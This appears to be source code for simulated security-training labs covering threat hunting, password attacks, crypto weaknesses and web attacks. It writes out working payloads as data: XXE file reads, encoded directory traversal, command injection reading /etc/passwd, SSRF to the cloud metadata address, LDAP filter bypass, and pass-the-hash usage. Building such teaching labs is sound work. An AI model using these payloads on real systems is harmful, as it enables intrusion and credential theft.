      const key = args.slice(1).join(" ").toLowerCase();
      if (args[0] !== "query" || !key.includes("run")) fail("usage: reg query HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run");
      return say(
        "HKEY_CURRENT_USER\\Software\\Microsoft\\Windows\\CurrentVersion\\Run\n" +
          "    OneDrive        REG_SZ    \"C:\\Program Files\\Microsoft OneDrive\\OneDrive.exe\" /background\n" +
          `    OneDriveSync    REG_SZ    powershell.exe -w hidden -enc ${ENCODED.slice(0, 24)}…   ← look-alike name, hidden encoded command`,
        [ev("hunt-reg", false, { id: "reg" })]
      );
    },
    base64: wrapBase64,
    schtasks: async () =>
      say(
        "TaskName:   \\Microsoft\\Windows\\WinUpdateCheck\n" +
          "Run As:     SYSTEM\nSchedule:   every 10 minutes\n" +
          `Task To Run: powershell.exe -w hidden -enc ${ENCODED.slice(0, 24)}…\n` +
          "(Real Windows Update tasks don't run hidden PowerShell.)",
        [ev("hunt-schtasks", false, { id: "schtasks" })]
      ),
    wevtutil: async ({ args }) => {
      const q = args.join(" ");
      if (!/4688/.test(q)) {
        return say("Use the event ID for process creation, e.g.  wevtutil qe Security /q:4688", [ev("hunt-events", true, { id: "other" })]);
      }
      return say(
        "Event 4688 (a new process was created):\n" +
          "  02:14:07  powershell.exe → procdump.exe -ma lsass.exe lsass.dmp     ← dumping credentials from memory\n" +
          "  02:15:30  powershell.exe → psexec.exe \\\\files01 -u northwind\\admin cmd.exe   ← lateral movement\n" +
          "  02:15:31  (on files01) PSEXESVC.exe started by northwind\\admin",
        [ev("hunt-events", false, { id: "4688" })]
      );
    },
    mitre: async ({ args }) => {
      const id = (args[0] ?? "").toUpperCase();
      const t = MITRE[id];
      if (!t) {
        return say(`Unknown technique. Try: ${Object.keys(MITRE).join(", ")}`, [ev("hunt-mitre", true, { id: "unknown" })]);
      }
      return say(`MITRE ATT&CK ${id}\n  Technique: ${t.name}\n  Tactic:    ${t.tactic}`, [ev("hunt-mitre", true, { id, name: t.name, tactic: t.tactic })], "ok");
    },
  };
  return { files: Object.fromEntries(Object.entries(files).map(([k, v]) => [k, utf8(v)])), meta: {}, commands };
}

/* ---------- 8. password & credential attacks ---------- */

const USERS = ["admin", "omar", "sara", "lina", "kevin", "nadia"];
const PASSWORDS: Record<string, string> = { admin: "T0p$ecret!Adm1n", omar: "Omar@1990", sara: "Winter2025!", lina: "L1na#Blue", kevin: "kevin123!X", nadia: "Spring#2026" };
const WORDLIST = ["123456", "password", "qwerty", "admin123", "letmein", "welcome1", "Winter2025!", "Summer2025!", "changeme"];
export const ADMIN_NTLM = "8846f7eaee8fb117ad06bdd830b7586c";

export function passwordEnv(): ShellEnv {
  const log: string[] = ["Dec 01 08:00:01 srv01 sshd[1022]: Accepted publickey for backup from 10.0.0.9"];
  let t = 0;
  const stamp = () => `Dec 01 09:${String(14 + Math.floor(t / 60)).padStart(2, "0")}:${String(t++ % 60).padStart(2, "0")}`;
  const locked = new Set<string>();
  const env: ShellEnv = { files: {}, meta: {} };
  const syncLog = () => (env.files["auth.log"] = utf8(log.join("\n") + "\n"));
  const readList = (name: string) => {
    const f = env.files[name.replace(/^\.\//, "")];
    if (!f) fail(`hydra: ${name}: file not found`);
    return fromUtf8(f!).split("\n").map((x) => x.trim()).filter(Boolean);
  };

  env.files = {
    "README.txt": utf8("Target: ssh://10.0.0.5 (srv01). Lockout policy: 5 failed logins → account locked.\nFiles: users.txt, words.txt, auth.log\n"),
    "users.txt": utf8(USERS.join("\n") + "\n"),
    "words.txt": utf8(WORDLIST.join("\n") + "\n"),
  };
  syncLog();

  env.commands = {
    hydra: async ({ args }) => {
      let user: string | undefined, userFile: string | undefined, pass: string | undefined, passFile: string | undefined, target: string | undefined;
      for (let i = 0; i < args.length; i++) {
        if (args[i] === "-l") user = args[++i];
        else if (args[i] === "-L") userFile = args[++i];
        else if (args[i] === "-p") pass = args[++i];
        else if (args[i] === "-P") passFile = args[++i];
        else target = args[i];
      }
      if (!target || !/10\.0\.0\.5/.test(target)) fail("usage: hydra -l <user> | -L <users file>  -p <password> | -P <wordlist>  ssh://10.0.0.5");
      const users = user ? [user] : userFile ? readList(userFile) : fail("hydra: give -l <user> or -L <file>");
      const pwds = pass ? [pass] : passFile ? readList(passFile) : fail("hydra: give -p <password> or -P <file>");
      const out: string[] = [`Hydra v9.5 — ${users!.length} user(s) × ${pwds!.length} password(s) against ssh://10.0.0.5`];
      const found: string[] = [];
      const newlyLocked: string[] = [];
      let attempts = 0;
      for (const u of users!) {
        let fails = 0;
        for (const p of pwds!) {
          if (locked.has(u)) break;
          attempts++;
          if (PASSWORDS[u] === p) {
            out.push(`[22][ssh] host: 10.0.0.5   login: ${u}   password: ${p}   ✔`);
            log.push(`${stamp()} srv01 sshd[2210]: Accepted password for ${u} from 203.0.113.50`);
            found.push(u);
            break;
          }
          fails++;
          log.push(`${stamp()} srv01 sshd[2210]: Failed password for ${u} from 203.0.113.50`);
          if (fails >= 5) {
            locked.add(u);
            newlyLocked.push(u);
            log.push(`${stamp()} srv01 pam_faillock: account ${u} LOCKED after 5 failures`);
            out.push(`[ERROR] ${u}: account locked after 5 failed attempts — stopping`);
          }
        }
      }
      syncLog();
      const mode = users!.length > 1 && pwds!.length === 1 ? "spray" : "brute";
      out.push(`${attempts} attempt(s) · ${found.length} valid password(s) found${newlyLocked.length ? ` · locked: ${newlyLocked.join(", ")}` : ""}`);
      return say(out.join("\n"), [ev("pw-hydra", found.length === 0, { id: mode, mode, attempts, found, locked: newlyLocked, users: users!.length, passwords: pwds!.length })], found.length ? "err" : undefined);
    },
    mimikatz: async ({ args }) => {
      if (!args.join(" ").toLowerCase().includes("sekurlsa::logonpasswords")) fail('usage: mimikatz sekurlsa::logonpasswords');
      return say(
        "mimikatz # sekurlsa::logonpasswords   (on pc-hr-21, where an admin logged in earlier)\n" +
          "  Username : sara\n  Domain   : NORTHWIND\n  NTLM     : 2b576acbe6bcfda7294d6bd18041b8fe\n\n" +
          `  Username : admin\n  Domain   : NORTHWIND\n  NTLM     : ${ADMIN_NTLM}\n` +
          "The NTLM HASH is enough — the attacker doesn't need the password itself.",
        [ev("pw-dump", false, { id: "dump", hash: ADMIN_NTLM })],
        "err"
      );
    },
    psexec: async ({ args }) => {
      const i = args.indexOf("-hashes");
      const hash = i >= 0 ? (args[i + 1] ?? "").replace(/^.*:/, "").toLowerCase() : "";
      const target = args.find((a) => a.includes("@")) ?? "";
      if (!hash || !target) fail("usage: psexec -hashes :<NTLM hash> admin@files01");
      if (!/^admin@files01/i.test(target)) fail("psexec: use the target admin@files01");
      const ok = hash === ADMIN_NTLM;
      return say(
        ok
          ? "[*] Authenticating to files01 with the NTLM hash (pass-the-hash)…\n[*] Starting service PSEXESVC on files01\nMicrosoft Windows [Version 10.0.20348]\nC:\\Windows\\system32> whoami\nnorthwind\\admin"
          : "[-] STATUS_LOGON_FAILURE — wrong hash. Copy the admin NTLM value from the mimikatz output.",
        [ev("pw-pth", !ok, { id: ok ? "success" : "failed" })],
        ok ? "err" : undefined
      );
    },
  };
  return env;
}

/* ---------- 9. cryptographic attacks ---------- */

const COLLISION_A = "d131dd02c5e6eec4693d9a0698aff95c2fcab58712467eab4004583eb8fb7f8955ad340609f4b30283e488832571415a085125e8f7cdc99fd91dbdf280373c5bd8823e3156348f5bae6dacd436c919c6dd53e2b487da03fd02396306d248cda0e99f33420f577ee8ce54b67080a80d1ec69821bcb6a8839396f9652b6ff72a70";
const COLLISION_B = "d131dd02c5e6eec4693d9a0698aff95c2fcab50712467eab4004583eb8fb7f8955ad340609f4b30283e4888325f1415a085125e8f7cdc99fd91dbd7280373c5bd8823e3156348f5bae6dacd436c919c6dd53e23487da03fd02396306d248cda0e99f33420f577ee8ce54b67080280d1ec69821bcb6a8839396f965ab6ff72a70";
const hex = (h: string) => new Uint8Array(h.match(/../g)!.map((x) => parseInt(x, 16)));

export function cryptoAttackEnv(): ShellEnv {
  const commands: Record<string, ShellCommand> = {
    birthday: async ({ args }) => {
      const bits = Number(args[0]);
      if (!Number.isInteger(bits) || bits < 8 || bits > 32) fail("usage: birthday <bits>   (8–32), e.g. birthday 16");
      const seen = new Map<number, number>();
      let tries = 0;
      // hash random messages with MD5, keep only the first <bits> bits, stop at the first repeat
      for (;;) {
        tries++;
        const h = parseInt(md5(randomBytes(8)).slice(0, 8), 16) >>> (32 - bits);
        if (seen.has(h)) break;
        seen.set(h, tries);
      }
      const expected = Math.round(1.2533 * Math.sqrt(2 ** bits));
      return say(
        `Birthday attack on a ${bits}-bit hash:\n  collision found after ${tries.toLocaleString()} random messages\n  expected ≈ √(2^${bits}) ≈ ${expected.toLocaleString()}\n  to hit ONE given hash you'd need ≈ 2^${bits} = ${(2 ** bits).toLocaleString()} tries`,
        [ev("cr-birthday", false, { id: String(bits), bits, tries, expected, preimage: 2 ** bits })]
      );
    },
    sslscan: async ({ args }) => {
      const host = args[0] ?? "";
      if (host === "shop.example") {
        return say(
          "Supported versions:  TLSv1.0 ✗  TLSv1.1 ✗  TLSv1.2 ✓\nCiphers:\n  TLSv1.0  RC4-SHA              ← broken stream cipher\n  TLSv1.0  DES-CBC3-SHA         ← 64-bit blocks: Sweet32 (a birthday attack on 3DES)\n  TLSv1.2  ECDHE-RSA-AES256-GCM-SHA384\nSigned with: sha1WithRSAEncryption ← collision-prone\nRisk: an on-path attacker can DOWNGRADE clients to TLS 1.0 + RC4.",
          [ev("cr-sslscan", false, { id: host, weak: ["TLSv1.0", "RC4", "3DES", "SHA-1"] })],
          "err"
        );
      }
      if (host === "bank.example") {
        return say("Supported versions:  TLSv1.2 ✓  TLSv1.3 ✓\nCiphers: TLS_AES_256_GCM_SHA384, ECDHE-RSA-AES256-GCM-SHA384\nSigned with: sha256WithRSAEncryption\nNo weak protocols or ciphers.", [ev("cr-sslscan", true, { id: host, weak: [] })], "ok");
      }
      return fail("usage: sslscan shop.example | sslscan bank.example");
    },
  };
  return {
    files: {
      "README.txt": utf8("msg1.bin and msg2.bin are two DIFFERENT 128-byte messages (published by Wang et al., 2004).\nCompare them with md5sum and sha256sum. Then try: birthday <bits>, sslscan <host>.\n"),
      "msg1.bin": hex(COLLISION_A),
      "msg2.bin": hex(COLLISION_B),
    },
    meta: {},
    commands,
  };
}

/* ---------- 10. application attacks ---------- */

const ETC_CONFIG = "db_host=10.0.20.5\ndb_user=shop_app\ndb_pass=Gr33n!Tea#88\napi_key=sk_live_51NwExample";
const ETC_PASSWD = "root:x:0:0:root:/root:/bin/bash\nwww-data:x:33:33:www-data:/var/www:/usr/sbin/nologin\nshop:x:1001:1001::/home/shop:/bin/bash";
const XXE_XML = `<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE order [ <!ENTITY secret SYSTEM "file:///etc/config"> ]>
<order>
  <customer>&secret;</customer>
  <item>Laptop Pro 14</item>
</order>`;

export function appEnv(): ShellEnv {
  const access: string[] = [
    "198.51.100.14 - - [01/Dec/2026:09:58:02] \"GET /products?id=12 HTTP/1.1\" 200 5120",
    "198.51.100.14 - - [01/Dec/2026:09:58:09] \"GET /cart HTTP/1.1\" 200 2311",
  ];
  let sec = 0;
  const env: ShellEnv = { files: {}, meta: {} };
  const log = (method: string, path: string, status: number, size: number) => {
    access.push(`203.0.113.50 - - [01/Dec/2026:10:0${Math.floor(sec / 60)}:${String(sec++ % 60).padStart(2, "0")}] "${method} ${path} HTTP/1.1" ${status} ${size}`);
    env.files["access.log"] = utf8(access.join("\n") + "\n");
  };
  env.files = {
    "README.txt": utf8("Target: http://victim.example (a test copy of the shop). Your requests are written to access.log.\nFiles: xxe.xml, stolen_cookie.txt, access.log\n"),
    "xxe.xml": utf8(XXE_XML + "\n"),
    "stolen_cookie.txt": utf8("session=9f1c2e7b\n"),
  };
  log("GET", "/", 200, 4096);

  env.commands = {
    curl: async ({ args }) => {
      let method = "GET";
      let data: string | undefined;
      let cookie: string | undefined;
      let url: string | undefined;
      for (let i = 0; i < args.length; i++) {
        if (args[i] === "-X") method = args[++i] ?? "GET";
        else if (args[i] === "-d" || args[i] === "--data") data = args[++i];
        else if (args[i] === "-b" || args[i] === "--cookie") cookie = args[++i];
        else if (!args[i].startsWith("-")) url = args[i];
      }
      if (!url || !/^https?:\/\/victim\.example/.test(url)) fail('usage: curl "http://victim.example/…"');
      const u = new URL(url!.replace(/;/g, "%3B").replace(/ /g, "%20"));
      // the raw (still encoded) query value — what the naive filter sees
      const rawQuery = (name: string) => {
        const m = new RegExp(`[?&]${name}=([^&]*)`).exec(url!);
        return m ? m[1] : "";
      };
      const path = u.pathname;

      // directory traversal (+ percent encoding vs a naive filter)
      if (path === "/" && rawQuery("show")) {
        const raw = rawQuery("show");
        if (raw.includes("../")) {
          log(method, `/?show=${raw}`, 403, 162);
          return say(`HTTP/1.1 403 Forbidden\nBlocked by input filter: “../” detected.`, [ev("app-traversal", true, { id: "blocked", raw })], "ok");
        }
        const decoded = decodeURIComponent(raw);
        if (/\.\.\//.test(decoded) && decoded.endsWith("etc/config")) {
          log(method, `/?show=${raw}`, 200, 98);
          return say(
            `HTTP/1.1 200 OK\nThe filter checked the ENCODED text (%2e%2e%2f) — the server decoded it to “${decoded}” AFTER the check (canonicalization).\n\n${ETC_CONFIG}`,
            [ev("app-traversal", false, { id: "leaked", raw, decoded })],
            "err"
          );
        }
        log(method, `/?show=${raw}`, 404, 120);
        return say("HTTP/1.1 404 Not Found", [ev("app-normal", true, { id: "404" })]);
      }

      // command injection
      if (path === "/ping") {
        const host = decodeURIComponent(rawQuery("host"));
        const m = /^([\w.]+)\s*(;|&&|\|)\s*(.+)$/.exec(host);
        log(method, `/ping?host=${rawQuery("host")}`, 200, m ? 410 : 120);
        if (!m) return say(`PING ${host}: 1 packet transmitted, 1 received, 0% loss`, [ev("app-normal", true, { id: "ping" })]);
        const cmd = m[3].trim();
        const out =
          cmd === "cat /etc/passwd" ? ETC_PASSWD : cmd === "id" ? "uid=33(www-data) gid=33(www-data)" : cmd === "whoami" ? "www-data" : cmd.startsWith("ls") ? "index.php\nconfig.php\nuploads" : `sh: ${cmd}: (simulated)`;
        return say(
          `PING ${m[1]}: 1 packet transmitted, 1 received\n--- the server also ran: ${cmd} ---\n${out}`,
          [ev("app-cmdi", false, { id: "cmdi", injected: cmd, sep: m[2] })],
          "err"
        );
      }

      // server-side request forgery
      if (path === "/preview") {
        const target = decodeURIComponent(rawQuery("url"));
        log(method, `/preview?url=${rawQuery("url")}`, 200, 300);
        if (target.startsWith("http://169.254.169.254")) {
          return say(
            "The SERVER fetched the address for you — from inside the cloud network:\n{\n  \"AccessKeyId\": \"ASIAEXAMPLE7Q2\",\n  \"SecretAccessKey\": \"wJalrEXAMPLEKEY+9xZ\",\n  \"Token\": \"IQoJb3JpZ2luX2VjE…\"\n}\nThese are the web server's cloud credentials.",
            [ev("app-ssrf", false, { id: "metadata", target })],
            "err"
          );
        }
        if (/localhost|127\.0\.0\.1/.test(target)) {
          return say("Internal admin panel (only reachable from the server itself):\n  Users · Orders · Delete database", [ev("app-ssrf", false, { id: "internal", target })], "err");
        }
        return say(`Preview of ${target}: <title>News</title>`, [ev("app-normal", true, { id: "preview" })]);
      }

      // XML external entity
      if (path === "/import") {
        const body = data?.startsWith("@") ? fromUtf8(env.files[data.slice(1)] ?? new Uint8Array()) : data ?? "";
        if (!body) fail('send the XML file:  curl -X POST --data @xxe.xml http://victim.example/import');
        const xxe = /<!ENTITY\s+\w+\s+SYSTEM\s+"file:\/\/\/etc\/config"/.test(body);
        log("POST", "/import", 200, xxe ? 260 : 80);
        return say(
          xxe
            ? `Order imported. Customer: \n${ETC_CONFIG}\n(The XML parser followed the external entity and pasted /etc/config into the reply.)`
            : "Order imported.",
          [ev(xxe ? "app-xxe" : "app-normal", !xxe, { id: xxe ? "xxe" : "import" })],
          xxe ? "err" : undefined
        );
      }

      // LDAP injection
      if (path === "/login") {
        const user = decodeURIComponent(rawQuery("user"));
        const pass = decodeURIComponent(rawQuery("pass"));
        const filter = `(&(uid=${user})(userPassword=${pass}))`;
        const injected = /\)\(&\)$/.test(user) || /\*\)\(/.test(user);
        const split = !injected && /\)\($/.test(user); // a raw & cut the URL in two
        log(method, `/login?user=${rawQuery("user")}&pass=…`, injected ? 302 : split ? 500 : 401, 0);
        return say(
          injected
            ? `LDAP filter built by the app:\n  ${filter}\nThe directory reads (&(uid=admin)(&)) — “(&)” is always TRUE — and ignores the rest.\n→ Logged in as admin without the password.`
            : split
            ? `LDAP filter: ${filter}\n500 — broken filter. Your raw & was read as a NEW URL parameter, so “&)” never reached the app.\nEncode it: & = %26  →  user=admin)(%26)`
            : `LDAP filter: ${filter}\n401 — invalid username or password.`,
          [ev(injected ? "app-ldap" : "app-normal", !injected, { id: injected ? "ldap" : "login", filter })],
          injected ? "err" : undefined
        );
      }

      // session replay
      if (path === "/account") {
        const ok = (cookie ?? "").replace(/^session=/, "") === "9f1c2e7b";
        log(method, "/account", ok ? 200 : 302, ok ? 1800 : 0);
        return say(
          ok
            ? "HTTP/1.1 200 OK\nWelcome back, Sara — Saved cards: •••• 4821 · Address: 12 Gulf Road\n(The server only checks the cookie, so a stolen cookie = Sara's session.)"
            : "HTTP/1.1 302 → /login  (no valid session cookie)",
          [ev(ok ? "app-replay" : "app-normal", !ok, { id: ok ? "replay" : "nocookie" })],
          ok ? "err" : undefined
        );
      }

      log(method, path, 200, 4096);
      return say("HTTP/1.1 200 OK  — ShopNova test shop", [ev("app-normal", true, { id: "home" })]);
    },
  };
  env.files["access.log"] = utf8(access.join("\n") + "\n");
  return env;
}

/* ---------- final mission: read the indicators ---------- */

export function finalEnv(): ShellEnv {
  const ip = (n: number) => `10.0.10.${n}`;
  const access = [
    `198.51.100.14 - - [06/Dec/2026:22:01:12] "GET / HTTP/1.1" 200 4096`,
    `198.51.100.31 - - [06/Dec/2026:22:03:40] "GET /products?id=4 HTTP/1.1" 200 5120`,
    `203.0.113.77 - - [06/Dec/2026:22:10:05] "GET /?show=../../etc/config HTTP/1.1" 403 162`,
    `203.0.113.77 - - [06/Dec/2026:22:10:19] "GET /?show=%2e%2e%2f%2e%2e%2fetc/config HTTP/1.1" 200 98`,
    `198.51.100.31 - - [06/Dec/2026:22:11:02] "GET /cart HTTP/1.1" 200 2311`,
    `203.0.113.77 - - [06/Dec/2026:22:12:44] "GET /admin HTTP/1.1" 404 120`,
    `198.51.100.14 - - [06/Dec/2026:22:15:30] "GET /products?id=9 HTTP/1.1" 200 4980`,
  ];
  const auth: string[] = [];
  const sprayUsers = ["admin", "omar", "sara", "lina", "kevin", "nadia", "fahad", "maryam"];
  sprayUsers.forEach((u, i) => auth.push(`Dec 06 23:40:${String(10 + i).padStart(2, "0")} vpn01 auth: Failed password for ${u} from 198.51.100.9`));
  auth.push("Dec 06 23:40:18 vpn01 auth: Accepted password for nadia from 198.51.100.9");
  auth.unshift("Dec 06 08:02:11 vpn01 auth: Accepted password for omar from 10.0.99.20");
  const dns: string[] = [];
  for (let m = 0; m < 12; m++) {
    dns.push(`00:${String(m).padStart(2, "0")}:05 ${ip(44)} telemetry-cdn.example`);
    if (m % 3 === 0) dns.push(`00:${String(m).padStart(2, "0")}:31 ${ip(12)} www.office.example`);
    if (m % 4 === 1) dns.push(`00:${String(m).padStart(2, "0")}:47 ${ip(30)} news.example`);
  }
  const netflow = [
    "bytes,src,dst,port",
    "2210000,10.0.10.12,198.51.100.80,443",
    "9800000,10.0.10.30,198.51.100.81,443",
    "6400000000,10.0.10.44,203.0.113.200,8443",
    "120000,10.0.10.44,198.51.100.82,53",
    "31000000,10.0.20.5,10.0.20.6,445",
  ];
  const proc = [
    "00:31:02 pc-44 explorer.exe → chrome.exe",
    "00:33:15 pc-44 powershell.exe → schtasks.exe /create /tn \"SysHealthCheck\" /sc minute /mo 10 /tr \"powershell -w hidden -enc SQBFAFgA…\"",
    "00:33:16 pc-44 powershell.exe → reg.exe query HKLM\\SAM",
    "00:40:00 pc-44 svchost.exe → MsMpEng.exe (Defender scan)",
  ];
  const files: Record<string, string> = {
    "README.txt": "Evidence from the weekend incident: access.log (web), auth.log (VPN), dns.log, netflow.csv, process.log\n",
    "access.log": access.join("\n") + "\n",
    "auth.log": auth.join("\n") + "\n",
    "dns.log": dns.join("\n") + "\n",
    "netflow.csv": netflow.join("\n") + "\n",
    "process.log": proc.join("\n") + "\n",
  };
  return { files: Object.fromEntries(Object.entries(files).map(([k, v]) => [k, utf8(v)])), meta: {} };
}
